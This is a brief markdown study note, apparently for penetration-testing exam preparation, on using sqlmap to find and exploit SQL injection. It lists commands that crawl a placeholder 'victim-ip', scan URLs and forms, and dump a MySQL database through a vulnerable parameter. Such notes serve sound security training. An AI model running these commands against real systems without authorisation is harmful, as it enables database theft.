## Goals
* Automated check for sql injection vulnerabilities
* Prohibited in exam.

## SQLMAP
Ref:
* https://www.scanforsecurity.com/scanning-techniques/sqlmap-advanced-guide.html

Scan target
* Scan GET URLs: sqlmap -u http://victim-ip --crawl=3 --batch --threads=5
* Scan GET URLs and forms: sqlmap -u http://victim-ip --crawl=3 --batch --forms --threads=5
* SQL injection points: /root/.sqlmap/output/victim-ip/log
* --batch uses default answer without asking.
* --threads=THREADS

![image](https://user-images.githubusercontent.com/55306768/70881230-75feab80-1ffe-11ea-8889-fbadfc95471b.png)

Dump database
* sqlmap -u http://victim-ip/comment.php?id=738 --dbms=mysql --dump --threads=5